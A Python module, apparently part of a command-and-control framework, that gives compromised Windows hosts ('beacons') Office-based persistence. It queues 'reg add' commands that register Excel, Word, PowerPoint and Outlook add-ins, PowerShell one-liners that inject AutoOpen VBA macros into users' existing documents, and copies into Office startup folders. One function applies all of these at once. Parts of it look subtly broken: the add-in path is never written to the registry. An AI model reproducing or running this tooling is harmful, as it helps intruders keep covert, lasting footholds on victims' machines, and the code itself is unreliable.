"""
Office Persistence — Microsoft Office add-in persistence
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class OfficePersistence:
    """
    Office persistence module
    
    Methods:
    - Excel add-ins
    - Word add-ins
    - PowerPoint add-ins
    - Outlook add-ins
    - VBA macro persistence
    - Office startup folders
    """
    
    # Office startup folders
    EXCEL_STARTUP = "C:\\Users\\%USERNAME%\\AppData\\Roaming\\Microsoft\\Excel\\XLSTART"
    WORD_STARTUP = "C:\\Users\\%USERNAME%\\AppData\\Roaming\\Microsoft\\Word\\STARTUP"
    POWERPOINT_STARTUP = "C:\\Users\\%USERNAME%\\AppData\\Roaming\\Microsoft\\PowerPoint\\Startup"
    OUTLOOK_STARTUP = "C:\\Users\\%USERNAME%\\AppData\\Roaming\\Microsoft\\Outlook\\Startup"
    
    # Registry paths for Office
    EXCEL_ADDINS = "HKEY_CURRENT_USER\\Software\\Microsoft\\Office\\Excel\\Addins"
    WORD_ADDINS = "HKEY_CURRENT_USER\\Software\\Microsoft\\Office\\Word\\Addins"
    POWERPOINT_ADDINS = "HKEY_CURRENT_USER\\Software\\Microsoft\\Office\\PowerPoint\\Addins"
    OUTLOOK_ADDINS = "HKEY_CURRENT_USER\\Software\\Microsoft\\Office\\Outlook\\Addins"
    
    @staticmethod
    def excel_addin(implant_id: str, name: str, addin_path: str) -> Optional[int]:
        """
        Install Excel add-in
        
        Args:
            implant_id: Beacon ID
            name: Add-in name
            addin_path: Add-in file path
            
        Returns:
            Task ID or None
        """
        key = f"{OfficePersistence.EXCEL_ADDINS}\\{name}"
        return manager.add_task(
            implant_id,
            f'reg add "{key}" /v "LoadBehavior" /t REG_DWORD /d "3" /f'
        )
    
    @staticmethod
    def word_addin(implant_id: str, name: str, addin_path: str) -> Optional[int]:
        """
        Install Word add-in
        
        Args:
            implant_id: Beacon ID
            name: Add-in name
            addin_path: Add-in file path
            
        Returns:
            Task ID or None
        """
        key = f"{OfficePersistence.WORD_ADDINS}\\{name}"
        return manager.add_task(
            implant_id,
            f'reg add "{key}" /v "LoadBehavior" /t REG_DWORD /d "3" /f'
        )
    
    @staticmethod
    def powerpoint_addin(implant_id: str, name: str, addin_path: str) -> Optional[int]:
        """
        Install PowerPoint add-in
        
        Args:
            implant_id: Beacon ID
            name: Add-in name
            addin_path: Add-in file path
            
        Returns:
            Task ID or None
        """
        key = f"{OfficePersistence.POWERPOINT_ADDINS}\\{name}"
        return manager.add_task(
            implant_id,
            f'reg add "{key}" /v "LoadBehavior" /t REG_DWORD /d "3" /f'
        )
    
    @staticmethod
    def outlook_addin(implant_id: str, name: str, addin_path: str) -> Optional[int]:
        """
        Install Outlook add-in
        
        Args:
            implant_id: Beacon ID
            name: Add-in name
            addin_path: Add-in file path
            
        Returns:
            Task ID or None
        """
        key = f"{OfficePersistence.OUTLOOK_ADDINS}\\{name}"
        return manager.add_task(
            implant_id,
            f'reg add "{key}" /v "LoadBehavior" /t REG_DWORD /d "3" /f'
        )
    
    @staticmethod
    def excel_vba(implant_id: str, file_path: str, macro_name: str) -> Optional[int]:
        """
        Install Excel VBA macro persistence
        
        Args:
            implant_id: Beacon ID
            file_path: Excel file path
            macro_name: Macro name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'powershell -command "$excel = New-Object -ComObject Excel.Application; $wb = $excel.Workbooks.Open(\'{file_path}\'); $vb = $wb.VBProject; $module = $vb.VBComponents.Add(1); $module.CodeModule.AddFromString(\'Sub AutoOpen()\\n{macro_name}\\nEnd Sub\'); $wb.Save(); $excel.Quit()"'
        )
    
    @staticmethod
    def word_vba(implant_id: str, file_path: str, macro_name: str) -> Optional[int]:
        """
        Install Word VBA macro persistence
        
        Args:
            implant_id: Beacon ID
            file_path: Word file path
            macro_name: Macro name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'powershell -command "$word = New-Object -ComObject Word.Application; $doc = $word.Documents.Open(\'{file_path}\'); $vb = $doc.VBProject; $module = $vb.VBComponents.Add(1); $module.CodeModule.AddFromString(\'Sub AutoOpen()\\n{macro_name}\\nEnd Sub\'); $doc.Save(); $word.Quit()"'
        )
    
    @staticmethod
    def copy_to_startup(implant_id: str, file_path: str, office_app: str = "excel") -> Optional[int]:
        """
        Copy file to Office startup folder
        
        Args:
            implant_id: Beacon ID
            file_path: File path
            office_app: Office application (excel, word, powerpoint, outlook)
            
        Returns:
            Task ID or None
        """
        startup_paths = {
            "excel": OfficePersistence.EXCEL_STARTUP,
            "word": OfficePersistence.WORD_STARTUP,
            "powerpoint": OfficePersistence.POWERPOINT_STARTUP,
            "outlook": OfficePersistence.OUTLOOK_STARTUP
        }
        
        startup_path = startup_paths.get(office_app.lower(), OfficePersistence.EXCEL_STARTUP)
        return manager.add_task(
            implant_id,
            f'copy "{file_path}" "{startup_path}"'
        )
    
    @staticmethod
    def create_all_persistence(implant_id: str, name: str, file_path: str) -> Dict[str, Optional[int]]:
        """
        Create all Office persistence methods
        
        Args:
            implant_id: Beacon ID
            name: Name base
            file_path: File path
            
        Returns:
            Dictionary of task IDs
        """
        results = {}
        results["excel"] = OfficePersistence.excel_addin(implant_id, f"{name}_excel", file_path)
        results["word"] = OfficePersistence.word_addin(implant_id, f"{name}_word", file_path)
        results["powerpoint"] = OfficePersistence.powerpoint_addin(implant_id, f"{name}_ppt", file_path)
        results["outlook"] = OfficePersistence.outlook_addin(implant_id, f"{name}_outlook", file_path)
        results["excel_startup"] = OfficePersistence.copy_to_startup(implant_id, file_path, "excel")
        results["word_startup"] = OfficePersistence.copy_to_startup(implant_id, file_path, "word")
        return results
